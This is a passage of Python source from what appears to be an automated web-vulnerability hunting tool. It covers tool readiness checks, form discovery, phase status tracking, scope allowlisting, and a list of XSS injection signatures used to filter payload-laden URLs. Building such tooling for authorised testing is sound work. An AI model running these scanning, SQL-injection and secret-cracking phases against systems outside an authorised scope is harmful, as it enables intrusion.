        if rc != 0 and not timed_out:
            _mark_degraded(_ph, f"exited non-zero (rc={rc}) — partial/failed coverage")
        _record_phase_manifest(
            _ph,
            cmd,
            rc,
            timed_out,
            watch_file,
            started_at=started_at,
            finished_at=finished_at,
        )
        return rc == 0

    except Exception as exc:
        log("err", f"run_live error: {exc}")
        return False


def _which(binary: str) -> bool:
    """Return True if binary exists on disk (absolute path) or in PATH."""
    name = os.path.basename(binary)
    # Registry entries may name ~/go/bin even when only a healthy Homebrew/PATH
    # installation exists. Resolve those entries identically to _tool_bin().
    # Unrelated explicit paths retain the ordinary file semantics below.
    if name in tool_resolution.PD_TOOLS and (
        os.path.sep not in binary or os.path.abspath(binary) == os.path.join(GOBIN, name)
    ):
        resolved, _ = tool_resolution.resolve(name, preferred=binary, gobin=GOBIN)
        return resolved is not None
    if os.path.isfile(binary):
        if os.access(binary, os.X_OK):
            return True
        if binary.endswith(".py") and os.access(binary, os.R_OK):
            return True
    if os.path.sep not in binary:
        go_candidate = os.path.join(GOBIN, binary)
        if os.path.isfile(go_candidate) and os.access(go_candidate, os.X_OK):
            return True
    return shutil.which(binary) is not None


# ── Lightpanda helpers ─────────────────────────────────────────────────────────
_LP_BIN = os.path.join(TOOLS_DIR, "lightpanda", "lightpanda")

def _lightpanda_bin() -> str | None:
    """Return path to lightpanda binary if installed and executable."""
    if os.path.isfile(_LP_BIN) and os.access(_LP_BIN, os.X_OK):
        return _LP_BIN
    # Also check PATH (e.g. if user installed manually)
    found = shutil.which("lightpanda")
    return found or None


def _install_lightpanda() -> bool:
    """
    Auto-download the lightpanda nightly binary for the current platform.
    Saves to ~/tools/lightpanda/lightpanda.
    Returns True on success.
    """
    import platform, urllib.request

    machine = platform.machine().lower()   # x86_64, arm64, aarch64
    system  = platform.system().lower()    # linux, darwin

    if system == "darwin":
        arch = "aarch64" if machine in ("arm64", "aarch64") else "x86_64"
        fname = f"lightpanda-{arch}-macos"
    elif system == "linux":
        arch = "aarch64" if machine in ("aarch64",) else "x86_64"
        fname = f"lightpanda-{arch}-linux"
    else:
        log("warn", f"lightpanda: unsupported platform {system}/{machine} (use Docker: lightpanda/browser:nightly)")
        return False

    url = f"https://github.com/lightpanda-io/browser/releases/download/nightly/{fname}"
    dest_dir = os.path.join(TOOLS_DIR, "lightpanda")
    os.makedirs(dest_dir, exist_ok=True)
    dest = os.path.join(dest_dir, "lightpanda")

    log("info", f"Downloading lightpanda from {url} → {dest}")
    try:
        req = urllib.request.Request(url, headers={"User-Agent": "hunt.py/1.0"})
        with urllib.request.urlopen(req, timeout=60) as resp, open(dest, "wb") as fp:
            fp.write(resp.read())
        os.chmod(dest, 0o755)
        log("ok", f"lightpanda installed → {dest}")
        return True
    except Exception as e:
        log("warn", f"lightpanda download failed: {e}")
        log("info", f"Manual install: curl -L -o {dest} {url} && chmod +x {dest}")
        return False


_LP_HEADER_OK: bool | None = None


def _lightpanda_supports_header() -> bool:
    """Cached probe: does this lightpanda build's ``fetch`` accept ``--header``?

    Some builds reject it ('unknown argument arg=--header'), which silently broke
    authenticated POST-parameter discovery (the fetch errored → 0 forms found). When it is
    unsupported we fall back to the cookie-capable HTTP path instead of passing a flag the
    binary rejects (which fetched 0 forms / an unauthenticated page).
    """
    global _LP_HEADER_OK
    if _LP_HEADER_OK is not None:
        return _LP_HEADER_OK
    lp = _lightpanda_bin()
    if not lp:
        _LP_HEADER_OK = False
        return False
    try:
        res = run_capture([lp, "fetch", "--help"], shell=False, merge_stderr=True, timeout=10)
        _LP_HEADER_OK = "--header" in (res.get("stdout", "") or "")
    except Exception:
        _LP_HEADER_OK = False
    return _LP_HEADER_OK


def _lightpanda_fetch_forms(url: str, cookies: str = "",
                             headers: dict | None = None,
                             timeout: int = 20,
                             exact_hosts=None,
                             errors: list[dict] | None = None) -> list[dict]:
    """
    Use lightpanda `fetch` to get JS-rendered HTML, then parse all <form> elements.
    Returns list of dicts: {action, method, inputs: [name, ...]}

    Falls back to plain requests if lightpanda is unavailable.  An exact
    allowlist bypasses Lightpanda entirely: only scoped HTTP GETs can enforce
    every redirect before it reaches the network.  This branch does not run JS.
    """
    from html.parser import HTMLParser

    class _FormParser(HTMLParser):
        def __init__(self):
            super().__init__()
            self.forms:   list[dict] = []
            self._cur:    dict | None = None

        def handle_starttag(self, tag, attrs):
            a = dict(attrs)
            if tag == "form":
                self._cur = {
                    "action": a.get("action", ""),
                    "method": (a.get("method", "GET")).upper(),
                    "inputs": [],
                }
                self.forms.append(self._cur)
            elif tag in ("input", "select", "textarea") and self._cur is not None:
                name = a.get("name", "")
                if name:
                    self._cur["inputs"].append(name)

        def handle_endtag(self, tag):
            if tag == "form":
                self._cur = None

    if exact_hosts is not None:
        from scoped_http import get as scoped_get
        from urllib.parse import urljoin

        req_headers = {"User-Agent": "Mozilla/5.0"}
        if cookies:
            req_headers["Cookie"] = cookies
        req_headers.update(headers or {})
        try:
            response = scoped_get(url, exact_hosts, headers=req_headers, timeout=timeout)
            try:
                parser = _FormParser()
                parser.feed(response.text)
                # A same-scope redirect can change the directory against which
                # relative actions resolve.  Never resolve them against the
                # original seed URL or launch a browser to infer the base URL.
                for form in parser.forms:
                    form["action"] = urljoin(response.url, form["action"])
                return parser.forms
            finally:
                response.close()
        except Exception as exc:
            error = {"page_url": url, "reason": str(exc)}
            if hasattr(exc, "destination"):
                error.update(source=exc.source, destination=exc.destination)
            if errors is not None:
                errors.append(error)
            _mark_degraded("post_params", f"scoped form fetch failed for {url!r}: {exc}")
            return []

    lp = _lightpanda_bin()
    # When cookies/headers are required for an AUTHENTICATED fetch but this lightpanda build
    # rejects --header, use the cookie-capable HTTP fallback instead of a flag it errors on.
    if lp and (cookies or headers) and not _lightpanda_supports_header():
        lp = None
    html_content = ""

    if lp:
        cmd_parts = [lp, "fetch", "--log_level", "warn"]
        if cookies:
            cmd_parts += ["--header", f"Cookie: {cookies}"]
        for k, v in (headers or {}).items():
            cmd_parts += ["--header", f"{k}: {v}"]
        cmd_parts.append(url)

        try:
            # Fork-safe (macOS Network.framework atfork SIGSEGV): posix_spawn, not run() fork().
            res = run_capture(cmd_parts, shell=False, merge_stderr=False, timeout=timeout)
            html_content = res["stdout"]
            if res["timed_out"]:
                log("warn", f"lightpanda fetch timeout on {url}")
            elif res["returncode"] != 0 and not html_content:
                log("warn", f"lightpanda fetch error on {url}: {res['stderr'][:200]}")
        except Exception as e:
            log("warn", f"lightpanda fetch exception on {url}: {e}")
    else:
        # Fallback: plain HTTP GET (no JS rendering)
        import urllib.request
        try:
            req_headers = {"User-Agent": "Mozilla/5.0"}
            if cookies:
                req_headers["Cookie"] = cookies
            for k, v in (headers or {}).items():
                req_headers[k] = v
            req = urllib.request.Request(url, headers=req_headers)
            with urllib.request.urlopen(req, timeout=timeout) as resp:
                html_content = resp.read().decode("utf-8", errors="replace")
        except Exception as e:
            log("warn", f"HTTP fallback fetch failed on {url}: {e}")

    if not html_content:
        return []

    parser = _FormParser()
    try:
        parser.feed(html_content)
    except Exception:
        pass
    return parser.forms


# ── Tool checks ────────────────────────────────────────────────────────────────
def check_tools() -> tuple[list, list]:
    installed, missing = [], []
    for name, binary, _ in TOOL_REGISTRY:
        if _which(binary):
            installed.append(name)
        else:
            missing.append(name)
    return installed, missing


def _httpx_readiness_reason(candidates: list[str] | None = None) -> str | None:
    """Reason string iff an httpx binary is PRESENT but not a healthy ProjectDiscovery
    httpx (crash / hang / the unrelated Python `httpx`). Returns None when a healthy PD
    httpx exists, or when no binary is present at all (absence is ``check_tools``' job).

    Mirrors recon.sh ``_resolve_pd_httpx`` candidate order and is BOUNDED — the
    ``-version`` probe is timed out so a hanging binary can never stall startup.
    ``candidates`` is injectable for testing; None uses the production search path.
    """
    # The injectable path preserves focused readiness tests; production uses
    # the same fingerprint-cached, fork-safe resolver as _tool_bin/_tool_env.
    resolved, reason = tool_resolution.resolve(
        "httpx", gobin=GOBIN, candidates=candidates,
        runner=subprocess.run if candidates is not None else None,
    )
    return None if resolved else reason


def check_tool_readiness(installed: list[str] | None = None) -> list[dict[str, str]]:
    """Lightweight readiness layer beyond binary presence (v9.24 audit-fix).

    ``check_tools`` only proves a binary exists on PATH. Several tools are
    present-but-broken: GitHound with no ``config.yml``, Kiterunner with no
    route wordlist, jwt_tool with no secrets wordlist, etc. Reporting them as
    "installed" then "0 results" masks the fact that they never really ran.

    Returns a list of ``{tool, reason}`` for installed tools that lack a
    required config / key / wordlist. Does NOT mutate the global accumulator —
    callers decide whether to surface (the run-time path uses ``_mark_degraded``
    when a tool actually executes degraded).
    """
    if installed is None:
        installed, _ = check_tools()
    installed_set = set(installed)
    gaps: list[dict[str, str]] = []

    # GitHound needs a config.yml carrying GitHub credentials. It searches
    # CWD then $HOME/.githound/config.yml (and historically ./config.yml).
    if "git-hound" in installed_set:
        # v10.5.0 — a missing config.yml OR one carrying only a placeholder token
        # both make git-hound crash; flag either as "not configured".
        if not _githound_config_ready(_githound_config_candidates()):
            gaps.append({"tool": "git-hound",
                         "reason": "no usable config.yml credential (GitHub creds missing or placeholder) — GitHub secret scan skipped; cannot invent tokens (set ~/.githound/config.yml)"})

    # Kiterunner needs an API-route wordlist; without one it bruteforces nothing.
    if "kiterunner" in installed_set:
        kr_wl = os.path.join(WORDLIST_DIR, "api-endpoints.txt")
        kr_wl_alt = os.path.join(WORDLIST_DIR, "routes-large.kite")
        if not (os.path.isfile(kr_wl) or os.path.isfile(kr_wl_alt)):
            gaps.append({"tool": "kiterunner",
                         "reason": "no API route wordlist (api-endpoints.txt / routes-large.kite) — run --setup-wordlists"})

    # jwt_tool weak-secret cracking needs a secrets wordlist.
    if "jwt_tool" in installed_set:
        jwt_wl = os.path.join(WORDLIST_DIR, "jwt-secrets.txt")
        if not os.path.isfile(jwt_wl):
            gaps.append({"tool": "jwt_tool",
                         "reason": "no jwt-secrets.txt wordlist — weak-secret cracking disabled (run --setup-wordlists)"})

    # httpx (critical): a present-but-broken httpx (segfault / hang / the Python
    # `httpx` CLI) passes a bare presence check yet silently zeroes the entire
    # live-host surface, so downstream phases assess an empty set as authoritative.
    # Probe it semantically (bounded) so the breakage is a surfaced readiness gap.
    _hx_reason = _httpx_readiness_reason()
    if _hx_reason:
        gaps.append({"tool": "httpx",
                     "reason": f"broken httpx — live-host probing fails closed to 0 hosts ({_hx_reason})"})

    # Required payload wordlists must exist AND be content-valid — a committed
    # '404: Not Found' blob silently zeroes a whole payload class. Surface each as a gap.
    for _wl in ("sqli-payloads.txt", "xss-payloads.txt", "ssrf-payloads.txt", "redirect-payloads.txt"):
        if not _wordlist_content_valid(os.path.join(WORDLIST_DIR, _wl)):
            gaps.append({"tool": _wl,
                         "reason": "payload wordlist missing or corrupt (404/HTML/too-small) — run --setup-wordlists"})

    try:
        runtime_path = _tool_env().get("PATH", "")
        gaps.extend(environment_readiness.check_environment_readiness(
            python_executable=sys.executable,
            which=lambda tool: shutil.which(tool, path=runtime_path),
        ))
    except Exception as exc:
        gaps.append({
            "tool": "environment-readiness",
            "reason": f"environment readiness check failed: {exc}",
        })

    return gaps


# ── Phase status mapping (v9.24 audit-fix) ─────────────────────────────────────
# The run_* helpers return ``True`` on skip/no-op paths (tool missing, no
# candidates, all-errored) as well as on real success, so the HUNT summary
# marked everything ✓. Phases now report a tri-state status string and the
# dashboard renders distinct glyphs.
PHASE_STATUS_RAN = "ran"        # executed and produced a result
PHASE_STATUS_SKIPPED = "skipped"  # skipped / N/A (tool absent, no candidates)
PHASE_STATUS_ERROR = "error"    # attempted but errored / produced nothing usable
PHASE_STATUS_PARTIAL = "partial"  # produced a result, but an optional tool was degraded
PHASE_STATUS_ABORTED = "aborted"  # interrupted (SIGINT/SIGTERM) — partial/no coverage, NOT complete
PHASE_STATUS_FAILED = "failed"    # requested, ran, but exited non-zero / crashed — NOT a clean skip

_PHASE_STATUS_GLYPH = {
    PHASE_STATUS_RAN:     "✓",
    PHASE_STATUS_SKIPPED: "∅",
    PHASE_STATUS_ERROR:   "✗",
    PHASE_STATUS_PARTIAL: "⚠",
    PHASE_STATUS_ABORTED: "⛔",
    PHASE_STATUS_FAILED:  "✗",
}


def phase_status_glyph(status: str) -> str:
    """Map a phase status to its display glyph (✓ / ⚠ / ∅ / ✗)."""
    return _PHASE_STATUS_GLYPH.get(status, "✓" if status else "∅")


def derive_phase_status(requested: bool, ran_truthy: bool,
                        degraded: bool = False, failed: bool = False) -> str:
    """Derive a phase status from the signals hunt_target has.

    * ``failed``  — requested and attempted but HARD-failed (non-zero exit / crash / signal).
                    Distinct from ``skipped`` so a broken phase never reads as a clean skip.
    * ``error``   — degraded AND produced nothing (tool broken, all candidates dead, import error).
    * ``partial`` — the phase RAN and produced a result, but an OPTIONAL tool was degraded. A
                    producing phase (e.g. JS analysis that extracted secrets) must NOT read as a
                    hard failure just because a fragile optional tool (e.g. secretfinder) broke.
    * ``skipped`` — not requested, or returned falsy.
    * ``ran``     — requested, returned truthy, not degraded.
    """
    if not requested:
        return PHASE_STATUS_SKIPPED
    if failed:
        return PHASE_STATUS_FAILED
    if degraded:
        return PHASE_STATUS_PARTIAL if ran_truthy else PHASE_STATUS_ERROR
    return PHASE_STATUS_RAN if ran_truthy else PHASE_STATUS_SKIPPED


_PHASE_TOOL_LABELS = {
    "recon": {"recon", "gf", "dnsx", "httpx", "katana", "gau", "wayback",
              "waybackurls", "waymore", "nmap", "naabu", "fingerprintx", "tlsx"},
    "scan": {"scan", "VULN SCAN", "nuclei", "csp", "upload", "sqli", "xss", "ssti"},
    "js_analysis": {"JS ANALYSIS", "js_analysis", "js_download", "secretfinder", "jsluice", "trufflehog"},
    "secret_hunt": {"SECRET HUNT", "git-hound", "trufflehog"},
    "param_discovery": {"PARAM DISCOVERY", "param_discovery", "arjun", "paramspider"},
    "post_params": {"POST-PARAMS", "post_params", "arjun"},
    "api_fuzz": {"API FUZZ", "api_fuzz", "api_discovery", "api_audit", "kiterunner", "feroxbuster"},
    "cors": {"CORS CHECK", "cors"},
    "cms_exploit": {"CMS EXPLOIT", "cms_exploit", "whatweb"},
    "rce_scan": {"RCE SCAN", "rce_scan"},
    "sqlmap": {"SQLMAP", "sqlmap_post"},
    "jwt_audit": {"JWT AUDIT", "jwt_tool"},
    "browser_scan": {"BROWSER SCAN", "browser"},
    "auth_bypass": {"auth_bypass", "nomore403"},
    "nuclei_dast": {"nuclei_dast", "nuclei"},
}
_PHASE_MANIFEST_LABELS = {
    "recon": {"RECON"}, "scan": {"VULN SCAN", "SCAN"},
    "js_analysis": {"JS ANALYSIS"}, "secret_hunt": {"SECRET HUNT"},
    "param_discovery": {"PARAM DISCOVERY"}, "post_params": {"POST-PARAMS"},
    "api_fuzz": {"API FUZZ"}, "cors": {"CORS CHECK"},
    "cms_exploit": {"CMS EXPLOIT"}, "rce_scan": {"RCE SCAN"},
    "sqlmap": {"SQLMAP", "SQLMAP POST"}, "jwt_audit": {"JWT AUDIT"},
    "browser_scan": {"BROWSER SCAN"},
}


def _phase_label_matches(value: str, labels: set[str]) -> bool:
    def normalize(label):
        return re.sub(r"[\s_-]+", " ", str(label or "").casefold()).strip()
    value = normalize(value)
    # A separated suffix handles batch labels without matching unrelated tools
    # such as `scanner.sh` merely because their name starts with `scan`.
    return any(value == (label := normalize(raw)) or value.startswith(label + " ")
               for raw in labels if raw)


def _phase_coverage_matches(phase: str, row: dict) -> bool:
    tool = row.get("tool_or_phase") or row.get("tool") or row.get("phase") or ""
    if str(tool).casefold() == "arjun":
        is_post = bool(re.search(r"\bpost\b", str(row.get("reason", "")), re.I))
        if phase == "param_discovery" and is_post:
            return False
        if phase == "post_params" and not is_post:
            return False
    return _phase_label_matches(tool, _PHASE_TOOL_LABELS.get(phase, {phase}))


def _update_phase_status(result: dict, findings_dir: str, *, coverage_rows=None) -> None:
    """Use execution evidence and coverage, not just legacy result booleans.

    No-finding invocations may have a falsy legacy result. Conversely a truthy
    result may mean only that applicability was evaluated (for example RCE on
    an IIS-only target). Explicit manifest skips and failures are authoritative.
    """
    requested = result.get("phase_requested")
    if not isinstance(requested, dict):
        return
    rows = list(phase_manifest.collect_coverage(findings_dir)
                if coverage_rows is None else coverage_rows)
    rows.extend({"tool": row["tool"], "reason": row["reason"],
                 "status": "aborted" if str(row["reason"]).startswith("ABORTED") else "degraded"}
                for row in _DEGRADED_CAPABILITIES)
    records = phase_manifest.read_manifest(findings_dir).get("phases", [])
    statuses = result.setdefault("phase_status", {})
    for phase, enabled in requested.items():
        if not enabled:
            statuses[phase] = PHASE_STATUS_SKIPPED
            continue
        labels = {phase} | _PHASE_MANIFEST_LABELS.get(phase, set())
        evidence = [row for row in records if _phase_label_matches(row.get("phase", ""), labels)]
        gaps = [row for row in rows if row.get("status", "degraded") in
                {"degraded", "failed", "aborted"} and _phase_coverage_matches(phase, row)]
        states = {row.get("status") for row in evidence + gaps}
        # Do not trust an old producer's optimistic status over its actual
        # exit/signal/timeout evidence (the manifest fold has the same rule).
        states.update(phase_manifest.derive_status(
            row.get("exit_code"), bool(row.get("timed_out")), row.get("signal"))
            for row in evidence)
        completed = bool(result.get(phase)) or any(row.get("status") == "ran" for row in evidence)
        if phase == "post_params" and result.get("recon_dir"):
            completed = completed or _file_nonempty(os.path.join(
                result["recon_dir"], "params", "post_params_done.marker"))
        if "aborted" in states:
            statuses[phase] = PHASE_STATUS_ABORTED
        elif "failed" in states:
            statuses[phase] = PHASE_STATUS_FAILED
        elif gaps or "degraded" in states:
            statuses[phase] = derive_phase_status(True, completed, degraded=True)
        elif evidence and evidence[-1].get("status") == "skipped":
            statuses[phase] = PHASE_STATUS_SKIPPED
        else:
            statuses[phase] = derive_phase_status(True, completed)


def _file_nonempty(path: str) -> bool:
    return os.path.isfile(path) and os.path.getsize(path) > 0


def _dir_has_files(path: str) -> bool:
    if not os.path.isdir(path):
        return False
    for _, _, files in os.walk(path):
        if files:
            return True
    return False


def _scope_host(value: str) -> str:
    """Return a normalized hostname from a URL or host[:port] scope value."""
    value = (value or "").strip()
    if not value:
        return ""
    try:
        parsed = urlsplit(value if "://" in value else f"//{value}")
        # Accessing .port validates malformed/out-of-range ports as well.
        _ = parsed.port
    except (TypeError, ValueError):
        return ""
    if parsed.username is not None or parsed.password is not None:
        return ""
    return (parsed.hostname or "").lower().rstrip(".")


def _exact_allowed_hosts(domain: str, recon_dir: str) -> set[str]:
    """Build the exact host set that discovered URLs may target actively.

    A persisted scope allowlist is authoritative.  For legacy non-scope-locked
    sessions, use the requested target plus same-tree hosts that recon actually
    recorded as live.  Later consumers compare URL hosts by exact membership,
    so a target-controlled form or OpenAPI document cannot introduce a new host.
    """
    scope_file = os.path.join(recon_dir, "scope", "allow.txt")
    if not os.path.exists(scope_file) and os.environ.get("SCOPE_ALLOW_FILE"):
        scope_file = os.environ["SCOPE_ALLOW_FILE"]
    if os.path.exists(scope_file) or os.environ.get("SCOPE_ALLOW_FILE"):
        try:
            hosts = set()
            with open(scope_file, encoding="utf-8", errors="replace") as source:
                for line in source:
                    value = line.strip()
                    if not value or value.startswith("#"):
                        continue
                    host = _scope_host(value)
                    if not host:
                        continue
                    parsed = urlsplit(value if "://" in value else f"//{value}")
                    port = parsed.port
                    hosts.add(f"{host}:{port}" if port not in (None, 80, 443) else host)
        except OSError:
            hosts = set()
        # A present-but-unreadable/empty allowlist fails closed.
        return hosts

    root_host = _scope_host(domain)
    allowed = {root_host} if root_host else set()
    try:
        network = ipaddress.ip_network(domain, strict=False)
    except ValueError:
        network = None

    for path in (
        os.path.join(recon_dir, "live", "urls.txt"),
        os.path.join(recon_dir, "urls", "live_hosts.txt"),
        os.path.join(recon_dir, "live", "httpx_full.txt"),
    ):
        if not os.path.isfile(path):
            continue
        try:
            lines = open(path, encoding="utf-8", errors="replace")
        except OSError:
            continue
        with lines:
            for line in lines:
                candidate = line.strip().split()[0] if line.strip() else ""
                host = _scope_host(candidate)
                if not host:
                    continue
                in_scope = False
                if network is not None:
                    try:
                        in_scope = ipaddress.ip_address(host) in network
                    except ValueError:
                        in_scope = False
                elif root_host:
                    in_scope = host == root_host or host.endswith("." + root_host)
                if in_scope:
                    allowed.add(host)
                    parsed = urlsplit(candidate if "://" in candidate else f"//{candidate}")
                    if parsed.port not in (None, 80, 443):
                        allowed.add(f"{host}:{parsed.port}")
    return allowed


def _url_in_exact_allowed_hosts(url: str, allowed_hosts: set[str]) -> bool:
    """Fail closed unless an HTTP(S) URL names one exact allowed host."""
    from scoped_http import allows
    return isinstance(url, str) and allows(url, allowed_hosts)


def _restrict_session_scope(domain: str, recon_dir: str, targets_file: str | None = None) -> set[str]:
    """Bind exact authority before consumers run, including scan-only/resume.

    Passive source evidence is retained. Only derived execution lists are
    filtered, so an earlier unlocked session cannot authorize a later locked run.
    """
    from scope_checker import scope_lock_allows, scope_lock_crawl_regex

    if targets_file:
        allowed = set(_read_targets_file(targets_file))
    else:
        try:
            network = ipaddress.ip_network(domain, strict=False)
        except ValueError:
            network = None
        if network is not None and "/" in domain:
            allowed = set()
            source = os.path.join(recon_dir, "subdomains", "all.txt")
            with open(source, encoding="utf-8") as candidates:
                for line in candidates:
                    candidate = line.strip()
                    try:
                        if ipaddress.ip_address(candidate) in network:
                            allowed.add(candidate)
                    except ValueError:
                        continue
        else:
            allowed = {domain}
    scope_lock_crawl_regex(allowed)  # validate every authority before persistence
    scope_dir = os.path.join(recon_dir, "scope")
    os.makedirs(scope_dir, exist_ok=True)
    with open(os.path.join(scope_dir, "allow.txt"), "w", encoding="utf-8") as output:
        output.write("\n".join(sorted(allowed)) + "\n")
    lists = (
        "subdomains/all.txt", "subdomains/resolved.txt", "live/urls.txt", "live/httpx_full.txt",
        "urls/all.txt", "urls/with_params.txt", "urls/js_files.txt", "urls/api_endpoints.txt",
        "urls/discovered_html.txt",
        "urls/live_hosts.txt", "params/top_urls.txt", "params/post_urls.txt",
        "priority/critical_hosts.txt", "priority/high_hosts.txt", "priority/medium_hosts.txt",
        "priority/low_hosts.txt", "priority/prioritized_hosts.txt",
    )
    for relative in lists:
        path = os.path.join(recon_dir, relative)
        if not os.path.isfile(path):
            continue
        with open(path, encoding="utf-8", errors="replace") as source:
            lines = [line for line in source if line.strip() and scope_lock_allows(line.split()[0], allowed)]
        with open(path, "w", encoding="utf-8") as output:
            output.writelines(lines)
    return allowed


def _manifest_phase_completed(findings_dir: str, *phase_names: str) -> bool | None:
    """Return latest manifest success for a phase, or None when unrecorded."""
    manifest_path = os.path.join(findings_dir, phase_manifest.MANIFEST_NAME)
    if not os.path.isfile(manifest_path):
        return None
    wanted = {
        re.sub(r"[^a-z0-9]+", " ", name.lower()).strip()
        for name in phase_names
    }
    matches: list[dict] = []
    try:
        records = phase_manifest.read_manifest(findings_dir).get("phases", [])
    except Exception:
        return None
    for record in records:
        if not isinstance(record, dict):
            continue
        key = re.sub(r"[^a-z0-9]+", " ", str(record.get("phase", "")).lower()).strip()
        if key in wanted or any(key.startswith(name + " batch ") for name in wanted):
            matches.append(record)
    if not matches:
        return None
    return matches[-1].get("status") == phase_manifest.PHASE_OK


_INCOMPLETE_ARTIFACT_NAME_PARTS = (
    "abort", "candidate", "coverage", "error", "failed", "manual",
    "partial", "stderr", "target", "timeout", "tmp",
)


def _dir_has_completion_artifact(path: str) -> bool:
    """Legacy resume fallback that ignores inputs, errors, and partial output."""
    if not os.path.isdir(path):
        return False
    for root, dirs, files in os.walk(path):
        dirs[:] = [d for d in dirs if d.lower() not in ("manual_review", ".tmp")]
        for name in files:
            lowered = name.lower()
            if any(part in lowered for part in _INCOMPLETE_ARTIFACT_NAME_PARTS):
                continue
            if _file_nonempty(os.path.join(root, name)):
                return True
    return False


def _phase_or_legacy_artifact(
    findings_dir: str,
    phase_names: tuple[str, ...],
    artifact_path: str,
) -> bool:
    manifest_result = _manifest_phase_completed(findings_dir, *phase_names)
    if manifest_result is not None:
        return manifest_result
    return _dir_has_completion_artifact(artifact_path)


def _line_count(path: str) -> int:
    if not os.path.isfile(path):
        return 0
    try:
        with open(path, errors="ignore") as fh:
            return sum(1 for line in fh if line.strip())
    except OSError:
        return 0


def _read_text(path: str) -> str:
    if not os.path.isfile(path):
        return ""
    try:
        with open(path, errors="ignore") as fh:
            return fh.read()
    except OSError:
        return ""


# Signals that an URL's query-string already contains a payload left by a
# previous tester / crawler (dalfox PoCs frequently land in gau/wayback).
# Feeding these to sqlmap wastes probes trying to inject around them. (v7.1.4)
_PAYLOAD_QUERY_SIGNALS: tuple[str, ...] = (
    "<script", "</script", "onerror=", "onauxclick=", "onclick=", "onload=",
    "onbegin=", "ontoggle=", "onstart=", "srcdoc=", "javascript:", "alert(",
    "confirm(", "prompt(", "<iframe", "<svg", "<img", "javascript%3a",
)

# Matches an URL-encoded ``<tag`` sequence (``%3C`` = ``<``) — catches arbitrary
# HTML tags left in query values, not just the few listed above. Case-insensitive
# via inline ``(?i)`` because URL encodings mix cases in the wild.
import re as _re_module  # local alias; hunt.py already imports re above
_PAYLOAD_ENCODED_TAG_RE = _re_module.compile(r"(?i)%3c[a-z/]")


def _looks_like_payload_url(url: str) -> bool:
    """True if the URL's query or path already carries an injection payload.

    Cheap heuristic — case-insensitive substring match on known JS-sink /
    XSS / SQLi signatures, plus a regex for URL-encoded ``<tag`` openers.
    Skipping these before feeding sqlmap avoids the cross-phase
    contamination observed on testfire.net where dalfox PoCs crawled back
    into ``urls/with_params.txt`` and became SQLi candidates.
    """
    lower = url.lower()
    if any(sig in lower for sig in _PAYLOAD_QUERY_SIGNALS):
        return True
    return bool(_PAYLOAD_ENCODED_TAG_RE.search(lower))


def _collect_urls_from_file(path: str, *, require_query: bool = False,
                            strip_query: bool = False, limit: int | None = None,
                            filter_payloads: bool = False) -> list[str]:
    urls: list[str] = []
    seen: set[str] = set()
    if not os.path.isfile(path):
        return urls
    try:
        with open(path, errors="ignore") as fh:
            for raw in fh:
                candidate = raw.strip()
                if not candidate.startswith(("http://", "https://")):
                    continue
                if require_query and "?" not in candidate:
                    continue
                if filter_payloads and _looks_like_payload_url(candidate):
                    continue
                parsed = urlsplit(candidate)
                if not parsed.scheme or not parsed.netloc:
                    continue
                normalized = candidate
                if strip_query:
                    path_part = parsed.path or "/"
                    normalized = f"{parsed.scheme}://{parsed.netloc}{path_part}"
                if normalized in seen:
                    continue
                seen.add(normalized)
                urls.append(normalized)
                if limit is not None and len(urls) >= limit:
                    break
    except OSError:
        return urls
    return urls


# ── Degraded-capability tracking (v9.24 audit-fix) ─────────────────────────────
# Tools may be *present* on PATH yet *broken* at runtime (missing config.yml,
# absent API key, missing wordlist, exited instantly with empty output, etc.).
# Binary-presence preflight can't see this. We accumulate a per-run list of
# {tool, reason} and persist it to ``<findings>/coverage.json`` so the reporter
# can render a "Degraded capabilities" section instead of silently reporting a
# clean/0-result scan for a tool that never actually ran.
_DEGRADED_CAPABILITIES: list[dict[str, str]] = []


def _mark_degraded(tool: str, reason: str) -> None:
    """Record a present-but-broken tool. De-duplicated on (tool, reason)."""
    entry = {"tool": tool, "reason": reason}
    if entry not in _DEGRADED_CAPABILITIES:
        _DEGRADED_CAPABILITIES.append(entry)
        log("warn", f"Degraded capability: {tool} — {reason}")


def _mark_aborted(phase: str, reason: str) -> None:
    """Record a phase aborted by interrupt (SIGINT/SIGTERM). Persisted via the
    coverage accumulator with an explicit ``ABORTED —`` marker so the reporter and
    resume logic never render an interrupted phase as ran / clean / complete."""
    _mark_degraded(phase or "subprocess", f"ABORTED — {reason}")


def _record_phase_manifest(phase: str, command: str, exit_code, timed_out: bool,
                           watch_file: str | None, *, started_at: datetime | None = None,
                           finished_at: datetime | None = None) -> None:
    """Best-effort: append a phase record (command, exit code, timeout, artifact counts)
    to the persistent phase_manifest.json. Uses the last-resolved findings dir; a no-op
    if none is known yet or the write fails — coverage/success also live in-memory."""
    fd = _LAST_FINDINGS_DIR
    if not fd:
        return
    counts: dict = {}
    try:
        if watch_file and os.path.isdir(watch_file):
            counts["artifacts"] = sum(len(fs) for _, _, fs in os.walk(watch_file))
        elif watch_file and os.path.isfile(watch_file):
            with open(watch_file, encoding="utf-8", errors="replace") as _fh:
                counts["lines"] = sum(1 for _ in _fh)
    except OSError:
        pass
    try:
        signal = abs(exit_code) if isinstance(exit_code, int) and exit_code < 0 else None
        # rc -9 is SIGKILL (watchdog / budget kill), not "this phase never started".
        killed_timeout = exit_code == -9 or signal == 9
        phase_manifest.record_phase(
            fd,
            phase,
            command=command,
            exit_code=exit_code,
            timed_out=bool(timed_out) or killed_timeout,
            signal=signal,
            start=started_at.isoformat() if started_at else None,
            end=finished_at.isoformat() if finished_at else None,
            artifact_counts=counts,
        )
    except Exception:
        pass


def _mark_truncated_recon(watch_file: str | None, watch_phase: str | None) -> None:
    """Drop a ``.recon_truncated`` sentinel when a RECON subprocess is killed by
    the watchdog / wall-clock timeout, so ``_collect_completed_steps`` re-runs the
    truncated recon on resume instead of treating partial httpx output as complete.

    No-op for non-recon phases. ``watch_file`` for the recon phase is the recon
    directory itself (see run_recon's run_live call)."""
    try:
        if not watch_phase or "recon" not in watch_phase.lower():
            return
        if not watch_file or not os.path.isdir(watch_file):
            return
        with open(os.path.join(watch_file, ".recon_truncated"), "w") as fh:
            fh.write("recon truncated by watchdog/timeout — re-run on resume\n")
    except OSError:
        pass


def _reset_degraded() -> None:
    """Clear the accumulator (per-target reset for multi-target runs)."""
    _DEGRADED_CAPABILITIES.clear()


def write_coverage_json(findings_dir: str) -> str | None:
    """Persist the degraded-capabilities list to ``<findings_dir>/coverage.json``.

    Integration contract with the reporter agent: a JSON list of
    ``{"tool": str, "reason": str}``. Always written (even when empty) so the
    reporter can distinguish "no degradations" from "coverage not measured".
    Returns the path written, or None on failure.
    """
    if not findings_dir:
